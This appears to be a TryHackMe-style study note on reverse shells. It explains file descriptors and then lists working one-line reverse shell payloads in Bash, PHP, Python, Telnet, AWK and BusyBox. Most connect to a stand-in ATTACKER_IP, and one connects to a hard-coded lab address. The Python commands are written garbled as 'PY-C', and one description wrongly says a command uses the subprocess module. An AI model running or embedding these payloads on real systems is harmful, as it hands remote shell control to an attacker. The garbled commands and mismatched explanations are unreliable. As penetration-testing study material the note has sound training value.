# Shell Payloads

## Overview

A shell payload can be a command or script. In a bind shell, it exposes the shell to an incoming connection. In a reverse shell, it sends a connection out to the attacker.

This note collects reverse shell payloads in Bash, PHP, Python, Telnet, AWK, and BusyBox.

## Key Concepts

### File Descriptors

A **file descriptor (FD)** is simply a number that Linux uses to identify an open input/output connection. Think of it like a label given to something your program can read from or write to.

When you run a program, Linux normally gives it these:

| FD | Name | Purpose |
| --- | --- | --- |
| `0` | stdin | Input |
| `1` | stdout | Normal output |
| `2` | stderr | Error output |

Many payloads work by pointing stdin, stdout, and stderr at a network socket.

## Practical Steps / Commands

### Bash Payloads

**Normal Bash reverse shell:**

```bash
target@tryhackme:~$ bash -i >& /dev/tcp/ATTACKER_IP/443 0>&1
```

Here, stdin (0) is made to use the same destination that stdout (1) is currently using.

**Bash read line reverse shell:**

```bash
target@tryhackme:~$ exec 5<>/dev/tcp/ATTACKER_IP/443; cat <&5 | while read line; do $line 2>&5 >&5; done
```

This creates a new file descriptor (`5` in this case) for the TCP connection. It reads a line, executes the line, and sends stdout and stderr back through FD 5.

**Bash with file descriptor 196 reverse shell:**

```bash
target@tryhackme:~$ 0<&196;exec 196<>/dev/tcp/ATTACKER_IP/443; sh <&196 >&196 2>&196
```

This reverse shell uses a file descriptor (`196` in this case) to establish a TCP connection. It allows the shell to read commands from the network and send output back through the same connection.

**Bash with file descriptor 5 reverse shell:**

```bash
target@tryhackme:~$ bash -i 5<> /dev/tcp/ATTACKER_IP/443 0<&5 1>&5 2>&5
```

### PHP Payloads

**PHP reverse shell using the exec function:**

```bash
target@tryhackme:~$ php -r '$sock=fsockopen("ATTACKER_IP",443);exec("sh <&3 >&3 2>&3");'
```

This reverse shell creates a socket connection to the attacker's IP on port `443`. It uses the `exec` function to execute a shell, redirecting standard input and output.

**PHP reverse shell using the shell_exec function:**

```bash
target@tryhackme:~$ php -r '$sock=fsockopen("ATTACKER_IP",443);shell_exec("sh <&3 >&3 2>&3");'
```

**PHP reverse shell using the system function:**

```bash
target@tryhackme:~$ php -r '$sock=fsockopen("ATTACKER_IP",443);system("sh <&3 >&3 2>&3");'
```

This reverse shell employs the `system` function, which executes the command and outputs the result to the browser.

`system()` is a PHP function that executes an operating-system command. For example, `system("whoami");` asks the OS to run `whoami`.

**PHP reverse shell using the passthru function:**

```bash
target@tryhackme:~$ php -r '$sock=fsockopen("ATTACKER_IP",443);passthru("sh <&3 >&3 2>&3");'
```

`passthru()` executes a command and passes raw output directly. This is useful when working with binary data.

**PHP reverse shell using the popen function:**

```bash
target@tryhackme:~$ php -r '$sock=fsockopen("ATTACKER_IP",443);popen("sh <&3 >&3 2>&3", "r");'
```

This reverse shell uses `popen` to open a process file pointer, allowing the shell to be executed.

### Python Payloads

Two Python ideas are important here.

**`os.dup2()`** duplicates one file descriptor onto another file descriptor:

```python
os.dup2(s.fileno(), fd)
```

**`pty.spawn("bash")`** starts an interactive Bash shell using a pseudo-terminal (PTY). Without a PTY, a shell connected through a socket may not behave like a normal interactive terminal.

In one variant, environment variables hold the target: `RHOST = ATTACKER_IP` and `RPORT = 443`. Python creates a socket and connects to the remote host. The socket file descriptor is then duplicated onto stdin (0), stdout (1), and stderr (2), and a bash shell is started.

With `pty.spawn("bash")`, Python starts Bash and connects it to a pseudo-terminal. You can then interact with it normally, for example running `whoami` and `pwd`.

**Python reverse shell using the subprocess module:**

```bash
target@tryhackme:~$ PY-C 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.4.99.209",443));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("bash")'
```

This reverse shell uses the `subprocess` module to spawn a shell. It sets up a similar environment to the Python reverse shell that exports environment variables.

**Short Python reverse shell:**

```bash
PY-C 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER_IP",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'
```

This reverse shell creates a socket (`s`) and connects to the attacker. It redirects standard input, output, and error to the socket using `os.dup2()`.

### Telnet Payload

**Telnet** is a network protocol and command-line tool used to connect to another computer over TCP.

In the payload, `TF=$(mktemp -u)` generates a temporary filename. The `$()` means: run the command inside and put its output into `TF`. With `mktemp -u`, the file is not really created; only the name is generated. Then `mkfifo` creates the named pipe file.

```bash
target@tryhackme:~$ TF=$(mktemp -u); mkfifo $TF && telnet ATTACKER_IP 443 0<$TF | sh 1>$TF
```

This reverse shell creates a named pipe using `mkfifo`. It connects to the attacker via Telnet on IP `ATTACKER_IP` and port `443`.

### AWK Payload

```bash
target@tryhackme:~$ awk 'BEGIN {s = "/inet/tcp/0/ATTACKER_IP/443"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

This reverse shell uses AWK's built-in TCP capabilities to connect to `ATTACKER_IP:443`. It reads commands from the attacker and executes them. Then it sends the results back over the same TCP connection.

### BusyBox Payload

```bash
target@tryhackme:~$ busybox nc ATTACKER_IP 443 -e sh
```

This BusyBox reverse shell uses Netcat (`nc`) to connect to the attacker at `ATTACKER_IP:443`. Once connected, it executes `/bin/sh`, exposing the command line to the attacker.

## Key Takeaways

- Most payloads do the same job: connect a socket to stdin, stdout, and stderr.
- Bash can do this with `/dev/tcp` and file descriptors.
- PHP, Python, Telnet, AWK, and BusyBox each have their own way to open the connection and start a shell.
- A PTY makes the shell behave like a normal interactive terminal.
